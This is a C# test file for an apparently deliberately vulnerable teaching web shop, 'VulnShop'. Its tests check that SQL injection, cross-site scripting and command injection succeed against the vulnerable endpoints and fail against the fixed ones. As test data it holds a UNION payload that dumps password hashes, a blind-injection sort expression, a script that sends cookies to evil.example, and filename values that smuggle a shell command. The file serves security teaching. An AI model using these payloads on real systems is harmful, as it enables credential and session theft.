using System.Net;
using System.Net.Http.Json;
using System.Text.Json;

namespace VulnShop.Tests;

/// <summary>Chapter 6 runs with its own export folder, so the tests can look at what the endpoints wrote.</summary>
public sealed class InjectionFactory : VulnShopFactory
{
    public string ExportPath { get; } = Path.Combine(Path.GetTempPath(), $"vulnshop-exports-{Guid.NewGuid():N}");

    protected override IReadOnlyDictionary<string, string> Settings => new Dictionary<string, string>
    {
        ["Exports:Path"] = ExportPath,
    };
}

public sealed class Ch06InjectionTests(InjectionFactory factory) : IClassFixture<InjectionFactory>
{
    private const string UnionPayload = "' UNION SELECT Id, UserName || ':' || PasswordHash, 0 FROM Users --";

    // ---------- SQL injection ----------

    [Fact]
    public async Task Vulnerable_search_returns_the_users_table()
    {
        var response = await factory.CreateClient()
            .GetAsync($"/vulnerable/ch06/products/search?q={Uri.EscapeDataString(UnionPayload)}");

        Assert.Equal(HttpStatusCode.OK, response.StatusCode);
        var rows = await response.Content.ReadFromJsonAsync<JsonElement[]>();
        Assert.Contains(rows!, r => r.GetProperty("name").GetString()!.StartsWith("admin:")); // admin's password hash
    }

    [Theory]
    [InlineData('A', "USB-C cable")]          // true: sorted by price, cheapest first
    [InlineData('X', "Mechanical keyboard")]  // false: sorted by -price, most expensive first
    public async Task Vulnerable_sort_parameter_leaks_data_one_question_at_a_time(char guess, string expectedFirst)
    {
        // Blind injection: no data comes back, but the order of the results answers a yes/no question.
        var sort = Uri.EscapeDataString(
            $"CASE WHEN substr((SELECT Role FROM Users WHERE UserName='admin'),1,1)='{guess}' THEN Price ELSE -Price END");

        var rows = await factory.CreateClient().GetFromJsonAsync<JsonElement[]>($"/vulnerable/ch06/products/search?sort={sort}");

        Assert.Equal(expectedFirst, rows![0].GetProperty("name").GetString());
    }

    [Fact]
    public async Task Fixed_search_treats_the_payload_as_text()
    {
        var response = await factory.CreateClient()
            .GetAsync($"/api/products/search?q={Uri.EscapeDataString(UnionPayload)}");

        Assert.Equal(HttpStatusCode.OK, response.StatusCode);
        Assert.Empty((await response.Content.ReadFromJsonAsync<JsonElement[]>())!);
    }

    [Fact]
    public async Task Fixed_search_still_finds_products()
    {
        var rows = await factory.CreateClient().GetFromJsonAsync<JsonElement[]>("/api/products/search?q=mug&sort=price");

        Assert.Single(rows!);
        Assert.Equal("Developer mug", rows![0].GetProperty("name").GetString());
    }

    [Fact]
    public async Task Fixed_search_rejects_an_unknown_sort_column()
    {
        var response = await factory.CreateClient().GetAsync("/api/products/search?sort=Price%3BDROP%20TABLE%20Users");

        Assert.Equal(HttpStatusCode.BadRequest, response.StatusCode);
    }

    // ---------- Cross-site scripting ----------

    private const string ScriptReview = "<script>fetch('https://evil.example/?c='+document.cookie)</script>";

    private async Task PostReview(string text)
    {
        var alice = await factory.ClientFor("alice");
        var response = await alice.PostAsJsonAsync("/api/products/2/reviews", new { text });
        Assert.Equal(HttpStatusCode.Created, response.StatusCode);
    }

    [Fact]
    public async Task Vulnerable_review_page_serves_the_script_as_markup()
    {
        await PostReview(ScriptReview);

        var html = await factory.CreateClient().GetStringAsync("/vulnerable/ch06/products/2/reviews/page");

        Assert.Contains(ScriptReview, html);
    }

    [Fact]
    public async Task Fixed_review_page_encodes_the_script()
    {
        await PostReview(ScriptReview);

        var response = await factory.CreateClient().GetAsync("/api/products/2/reviews/page");
        var html = await response.Content.ReadAsStringAsync();

        Assert.Equal("text/html", response.Content.Headers.ContentType?.MediaType);
        Assert.DoesNotContain("<script>", html);
        Assert.Contains("&lt;script&gt;", html);
    }

    // ---------- Command injection ----------

    [Fact]
    public async Task Vulnerable_export_runs_a_second_command()
    {
        if (OperatingSystem.IsWindows()) return; // the vulnerable version shells out to /bin/sh
        var marker = Path.Combine(factory.ExportPath, $"pwned-{Guid.NewGuid():N}");
        var admin = await factory.ClientFor("admin");

        var name = Uri.EscapeDataString($"x' ; touch '{marker}' ; echo '");
        await admin.PostAsync($"/vulnerable/ch06/admin/exports?name={name}", null);

        Assert.True(File.Exists(marker));
    }

    [Fact]
    public async Task Fixed_export_rejects_a_name_with_shell_characters()
    {
        var admin = await factory.ClientFor("admin");

        var response = await admin.PostAsync($"/api/admin/exports?name={Uri.EscapeDataString("x; touch /tmp/pwned")}", null);

        Assert.Equal(HttpStatusCode.BadRequest, response.StatusCode);
    }

    [Fact]
    public async Task Fixed_export_creates_the_archive_without_a_shell()
    {
        var admin = await factory.ClientFor("admin");

        var response = await admin.PostAsync("/api/admin/exports?name=orders-2026-11", null);

        Assert.Equal(HttpStatusCode.OK, response.StatusCode);
        Assert.True(File.Exists(Path.Combine(factory.ExportPath, "orders-2026-11.tar.gz")));
    }
}
